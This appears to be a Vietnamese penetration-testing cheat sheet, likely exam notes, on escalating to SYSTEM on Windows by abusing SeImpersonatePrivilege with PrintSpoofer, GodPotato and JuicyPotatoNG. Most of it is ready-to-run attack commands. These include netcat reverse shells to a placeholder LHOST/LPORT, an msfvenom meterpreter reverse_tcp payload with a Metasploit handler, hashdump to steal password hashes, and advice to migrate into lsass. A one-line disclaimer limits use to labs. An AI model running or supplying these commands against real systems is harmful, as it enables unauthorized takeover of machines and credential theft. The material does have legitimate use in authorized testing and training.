# Leo quyền Windows bằng SeImpersonate

> Dùng khi shell hiện tại có `SeImpersonatePrivilege` (hoặc `SeAssignPrimaryTokenPrivilege`).
> Chỉ dùng trong lab hoặc hệ thống được phép kiểm thử. Thay `<LHOST>`, `<LPORT>` bằng giá trị thực.

## 0. Khi nào dùng

Các context hay gặp quyền này:

| Context | Ghi chú |
|---|---|
| `IIS APPPOOL\<tên>` | App pool của IIS/SharePoint, mặc định có SeImpersonate |
| `NT AUTHORITY\NETWORK SERVICE` | Service chạy mạng, MSSQL, IIS cũ |
| `NT AUTHORITY\LOCAL SERVICE` | Một số service hệ thống |
| Service account do admin cấu hình | Kiểm tra `whoami /priv` trước khi kết luận |

Kiểm tra:

```cmd
whoami
whoami /priv
```

hoặc trong meterpreter:

```text
getprivs
```

Kỳ vọng thấy:

```text
SeImpersonatePrivilege        Impersonate a client after authentication  Enabled
```

Quyền có thể đang `Disabled` trong token; Potato sẽ tự bật khi chạy.

## 1. PrintSpoofer (Server 2016/2019)

Upload từ meterpreter:

```text
upload /home/kali/Desktop/tool/train/exam/cheatseet/tool/PrintSpoofer64.exe C:\Windows\Temp\PrintSpoofer64.exe
shell
```

Chạy:

```cmd
cd C:\Windows\Temp
PrintSpoofer64.exe -i -c cmd
whoami
```

Kỳ vọng: `nt authority\system`.

Reverse shell SYSTEM:

```cmd
PrintSpoofer64.exe -c "C:\Windows\Temp\nc64.exe -e cmd.exe <LHOST> <LPORT>"
```

Điều kiện: Print Spooler đang chạy. Nếu service bị tắt hoặc Windows bản mới, chuyển sang GodPotato.

## 2. GodPotato (Server 2012–2022)

```cmd
GodPotato-NET4.exe -cmd "cmd /c whoami"
GodPotato-NET4.exe -cmd "cmd /c C:\Windows\Temp\nc64.exe -e cmd.exe <LHOST> <LPORT>"
```

GodPotato không phụ thuộc Print Spooler; dùng khi PrintSpoofer lỗi.

## 3. JuicyPotatoNG (fallback)

```cmd
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami > C:\Windows\Temp\out.txt"
type C:\Windows\Temp\out.txt
```

## 4. Lấy meterpreter quyền SYSTEM

Tạo payload trên Kali:

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o /tmp/met-system.exe
```

Mở handler:

```text
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST <LHOST>
set LPORT <LPORT>
set ExitOnSession false
exploit -j
```

Upload `met-system.exe` vào `C:\Windows\Temp`, sau đó từ shell SYSTEM:

```cmd
PrintSpoofer64.exe -c "C:\Windows\Temp\met-system.exe"
```

Kiểm tra lại:

```text
sessions -l
sessions -i <id>
getuid
```

## 5. Sau khi có SYSTEM

```text
getuid
hashdump
```

hoặc trong cmd:

```cmd
whoami
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
```

- `hashdump` cần quyền SYSTEM/Admin.
- Nếu cần giữ session lâu, `migrate` sang process ổn định (ví dụ `lsass.exe`).

## 6. Lỗi thường gặp

| Hiện tượng | Nguyên nhân / xử lý |
|---|---|
| `PrintSpoofer64.exe` báo thiếu privilege | Không có `SeImpersonatePrivilege`; kiểm tra `whoami /priv`, thử GodPotato hoặc đổi context. |
| PrintSpoofer treo ở `Named pipe listening...` | Print Spooler không chạy/bị chặn; dùng GodPotato hoặc JuicyPotatoNG. |
| `getsystem` trong meterpreter fail | Meterpreter không mượn được token; dùng Potato bên ngoài rồi bắt session mới. |
| Potato chạy OK nhưng không thấy shell mới | `<LHOST>` không reachable từ target hoặc handler chưa listen đúng `LPORT`. |
